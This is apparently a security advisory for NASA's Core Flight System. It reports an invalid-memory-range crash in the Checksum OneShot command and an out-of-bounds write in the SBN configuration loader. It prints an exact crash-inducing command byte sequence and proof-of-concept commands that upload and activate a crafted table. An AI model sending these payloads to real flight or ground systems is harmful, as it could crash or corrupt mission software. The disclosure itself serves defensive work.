### Overview

- Vendor : NASA Core Flight System
- Product : NASA cFS
- Entries : 2 independent vulnerability entries

### Entry index

| Entry | Vulnerability | Standalone report |
|---|---|---|
| CFS-01 | CS OneShot command accepts an invalid memory range | `entries/CFS-01_CS_ONE_SHOT_invalid_address/entry.md` |
| CFS-02 | SBN protocol module count causes adjacent-structure writes | `entries/CFS-02_sbn_protocol_module_count_oob_write/entry.md` |

### CFS-01 — CS OneShot command accepts an invalid memory range

Standalone entry and attachments: `entries/CFS-01_CS_ONE_SHOT_invalid_address/`.

#### Overview

- Vendor : NASA Core Flight System
- Product : cFS Checksum application
- Version : v7.0.2-rc1, commit 63b6f8d
- Vulnerability Class : Improper Input Validation (CWE-20)

#### Description

A vulnerability was identified in the Checksum application's `CS_ONE_SHOT` command path in NASA cFS (v7.0.2-rc1, commit 63b6f8d). `CS_OneShotCmd()` relies on `CFE_PSP_MemValidateRange()` to validate the caller-supplied address and size before starting the OneShot child task. The pc-linux PSP registers the entire address space from 0 through `SIZE_MAX` as RAM, and its range test rejects only integer wrap. A `CS_ONE_SHOT` command can therefore supply the 64-bit address `0xABABABABABABABAB` and a nonzero size, pass validation and start asynchronous checksum computation. The child task dereferences the invalid address in `CFE_ES_CalculateCRC()` at `cs_compute.c:796`, causing SIGSEGV and terminating the cFS process. The result applies to the pc-linux memory configuration and its CI_LAB UDP command entry point.

#### Vulnerability details

`apps/cs/fsw/src/cs_cmds.c:497-534` — the command validates the range and, on success, saves the address and creates the child task:

```c
Status = CFE_PSP_MemValidateRange(CmdPtr->Payload.Address, CmdPtr->Payload.Size, CFE_PSP_MEM_ANY);

if (Status == CFE_SUCCESS)
{
    if (CS_AppData.HkPacket.Payload.RecomputeInProgress == false
        && CS_AppData.HkPacket.Payload.OneShotInProgress == false)
    {
        CS_AppData.HkPacket.Payload.LastOneShotAddress = CmdPtr->Payload.Address;
        CS_AppData.HkPacket.Payload.LastOneShotSize    = CmdPtr->Payload.Size;
        ...
        Status = CFE_ES_CreateChildTask(&ChildTaskID,
                                        CS_ONESHOT_TASK_NAME,
                                        CS_OneShotChildTask,
```

`apps/cs/config/default_cs_msgdefs.h:120-126` — on this build `CFE_ES_MemAddress_t` is a 64-bit address, followed by two 32-bit values:

```c
typedef struct
{
    CFE_ES_MemAddress_t Address;
    uint32              Size;
    uint32 MaxBytesPerCycle;
} CS_OneShotCmd_Payload_t;
```

`psp/fsw/shared/src/cfe_psp_memrange.c:35-54` — validation computes `Address + Size` and rejects only a wrapped end address:

```c
cpuaddr EndAddressToTest = Address + Size;
...
if (EndAddressToTest < StartAddressToTest)
{
    return CFE_PSP_INVALID_MEM_RANGE;
}
```

`psp/fsw/pc-linux/src/cfe_psp_memory.c:630-635` — the pc-linux memory table accepts every address in the CPU address range:

```c
CFE_PSP_MemRangeSet(0, CFE_PSP_MEM_RAM, 0, SIZE_MAX, CFE_PSP_MEM_SIZE_DWORD, CFE_PSP_MEM_ATTR_READWRITE);
```

`apps/cs/fsw/src/cs_compute.c:787-803` — the child task passes the saved address directly to the CRC routine:

```c
NumBytesRemainingCycles = CS_AppData.HkPacket.Payload.LastOneShotSize;
FirstAddrThisCycle      = CS_AppData.HkPacket.Payload.LastOneShotAddress;
MaxBytesPerCycle        = CS_AppData.HkPacket.Payload.LastOneShotMaxBytesPerCycle;

while (NumBytesRemainingCycles > 0)
{
    NumBytesThisCycle = ((MaxBytesPerCycle < NumBytesRemainingCycles) ? MaxBytesPerCycle : NumBytesRemainingCycles);

    NewChecksumValue = CFE_ES_CalculateCRC((void *)(FirstAddrThisCycle),
                                           NumBytesThisCycle,
                                           NewChecksumValue,
                                           CS_DEFAULT_ALGORITHM);
```

#### PoC

The complete 24-byte CCSDS command sent to the CI_LAB UDP port is:

```text
18 9f c0 00 00 11 02 ab ab ab ab ab ab ab ab ab
ab ab ab ab ab ab ab ab ab
```

The first six bytes are the message ID, sequence control and CCSDS length. Byte 6 is the command code `0x02`; byte 7 is the checksum. The payload starts at offset 8:

| offset | field | value |
|---|---|---|
| 8-15 | `Address`, little-endian host representation | `0xABABABABABABABAB` |
| 16-19 | `Size` | `0xABABABAB` |
| 20-23 | `MaxBytesPerCycle` | `0xABABABAB` |

The declared CCSDS length is `0x0011`, corresponding to 24 total bytes, which matches the expected `CS_ONE_SHOT` command length. Send the attached `entries/CFS-01_CS_ONE_SHOT_invalid_address/poc/poc.bin` once to UDP port 1234 of a freshly started instance:

```bash
cd entries/CFS-01_CS_ONE_SHOT_invalid_address/poc
python3 send_poc.py 1234 poc.bin
```

#### Observation

The command passes `CS_VerifyCmdLength()` and `CFE_PSP_MemValidateRange()`. GDB shows the PSP validation status `0` and the OneShot task receives the invalid address. The process then stops in that task:

```text
Thread 28 "CS_OneShotTask" received signal SIGSEGV
#0 CFE_ES_ComputeCRC_Algo_16_ARC  cfe_es_crc.c:84
#1 CFE_ES_CalculateCRC
#2 CS_OneShotChildTask            cs_compute.c:796
#3 CFE_ES_TaskEntryPoint
```

At the crash, `DataPtr=0xabababababababab` and `DataLength=2880154539` (`0xABABABAB`). The faulting instruction is `movzbl (%rax),%eax`, an invalid read. Independent runs without GDB also terminate the `core-cpu1` process with return code -11.

A control command using a valid EEPROM address, `Size=16` and `MaxBytesPerCycle=16` completes the OneShot computation normally and leaves the process running.

The following captures show the actual replay and the diagnostic output described above.

![CS OneShot task stops at the invalid-address CRC operation](entries/CFS-01_CS_ONE_SHOT_invalid_address/image/CS_ONE_SHOT_invalid_address/poc_20261221.png)

![CS OneShot task stops at the invalid-address CRC operation (2)](entries/CFS-01_CS_ONE_SHOT_invalid_address/image/CS_ONE_SHOT_invalid_address/poc_20261221_plain.png)

#### References

- https://github.com/nasa/cFS (NASA Core Flight System upstream)

### CFS-02 — SBN protocol module count causes adjacent-structure writes

Standalone entry and attachments: `entries/CFS-02_sbn_protocol_module_count_oob_write/`.

#### Overview

- Vendor : NASA Core Flight System
- Product : cFS Software Bus Network application
- Version : cFS v7.0.2-rc1, SBN as bundled
- Vulnerability Class : Out-of-bounds Write (CWE-787)

#### Description

A vulnerability was identified in the SBN configuration loader of NASA cFS v7.0.2-rc1. `LoadConf()` uses the table-controlled `ProtocolCnt` as the loop bound for `IfOps[]` and `ProtocolModules[]`, but neither the table registration nor the loop checks that the count is at most `SBN_MAX_MOD_CNT` (8). A crafted configuration with 9 successfully initialized protocol entries reaches index 8. The resulting `IfOps[8]` write lands in adjacent global storage and overwrites `ProtocolModules[0]` and `ProtocolModules[1]`; the following module-ID store advances into the adjacent filter-module storage. The table can be uploaded through CFDP and activated through the table services, followed by the SBN reload command, without replacing a local startup file or restarting ES.

#### Vulnerability details

`apps/sbn/fsw/platform_inc/sbn_platform_cfg.h:88-89` defines the capacity as 8, while `apps/sbn/fsw/src/sbn_app.h:96-102` places the protocol interface, protocol module-ID and filter module-ID arrays consecutively in `SBN_AppData`:

```c
SBN_IfOps_t           *IfOps[SBN_MAX_MOD_CNT];
CFE_ES_ModuleID_t      ProtocolModules[SBN_MAX_MOD_CNT];
CFE_ES_ModuleID_t      FilterModules[SBN_MAX_MOD_CNT];
```

`apps/sbn/fsw/src/sbn_app.c:1167-1189` performs no count check before the two indexed writes:

```c
for (ModuleIdx = 0; ModuleIdx < SBN_AppData.ConfTbl->ProtocolCnt; ModuleIdx++)
{
    Ops = (SBN_IfOps_t *)LoadConf_Module(
        &SBN_AppData.ConfTbl->ProtocolModules[ModuleIdx], &ModuleID);
    ...
    if (Ops->InitModule(...) != SBN_SUCCESS)
    {
        return SBN_ERROR;
    }

    SBN_AppData.IfOps[ModuleIdx]           = Ops;
    SBN_AppData.ProtocolModules[ModuleIdx] = ModuleID;
}
```

`apps/sbn/fsw/src/sbn_app.c:1429-1433` — SBN registers the configuration table with a NULL validation callback:

```c
    if ((Status = CFE_TBL_Register(&SBN_AppData.ConfTblHandle,
                                   "SBN_ConfTbl",
                                   sizeof(SBN_ConfTbl_t),
                                   CFE_TBL_OPT_DEFAULT,
                                   NULL))
        != CFE_SUCCESS)
```

`ProtocolCnt` is an `8`-bit field in the configuration table, and the table service does not impose the SBN-specific module-count limit.

The 9th iteration also has a table-layout constraint: the configuration structure stores `8` complete protocol entries before `ProtocolCnt`. Index 8 therefore reads a 102-byte alias region beginning at the count field and continuing into padding and the first filter entry, rather than a separate 9th protocol entry. The PoC places a valid `SBN_UDP_Ops` symbol and base EID in that aliased region and sets `FilterCnt=0` and `PeerCnt=0`. Entries 0–8 must all load and initialize before the out-of-bounds stores are reached.

#### PoC

The attached `entries/CFS-02_sbn_protocol_module_count_oob_write/poc/sbn_proto9.tbl` is a 5084-byte CFE table image containing the crafted protocol count and aliased 9th entry. The `entries/CFS-02_sbn_protocol_module_count_oob_write/poc/remote_cfs_probe.py` script provides CFDP upload, TBL LOAD/ACTIVATE and SBN reload commands for the pc-linux CI_LAB UDP entry point.

Using an isolated cFS instance with CF, CI_LAB and SBN enabled:

```bash
python3 remote_cfs_probe.py --cfdp --file sbn_proto9.tbl \
  --dest /cf/tmp/sbn_proto9.tbl --wakeups 18
python3 remote_cfs_probe.py --tbl --tbl-file /cf/tmp/sbn_proto9.tbl \
  --activate SBN.SBN_ConfTbl --sbn-reload
```

The first command uploads the table through CFDP. The second loads and activates it in the table service and then sends the 8-byte SBN command with message ID `0x18FA` and command code 110. That reload path calls `Cleanup()` and `CFE_TBL_Update()` before re-entering `Init()` and `LoadConf()`.

#### Observation

The uploaded table matches the source file by SHA-256, and TBL reports a successful load into the working buffer. During the reload, all 9 protocol entries reach initialization. GDB at the 9th iteration shows:

```text
PREWRITE idx=8 ... Ops=0x7ffff70000c0
IfOps8_addr=0x7ffff7138a10
ProtocolModules8_addr=0x7ffff7138a30
AFTER_IFOP_WRITE IfOps8=0x7ffff70000c0 expected Ops=0x7ffff70000c0
```

In this build, `IfOps[8]` overlaps the first two 4-byte protocol module IDs. Instruction-level inspection of the following store places `ProtocolModules[8]` in the adjacent filter-module array.

The following captures show the actual replay and the diagnostic output described above.

![Ninth protocol-module initialization and adjacent-array observation](entries/CFS-02_sbn_protocol_module_count_oob_write/image/sbn_protocol_module_count_oob_write/poc_20261221.png)

#### References

- https://github.com/nasa/cFS (NASA Core Flight System upstream)
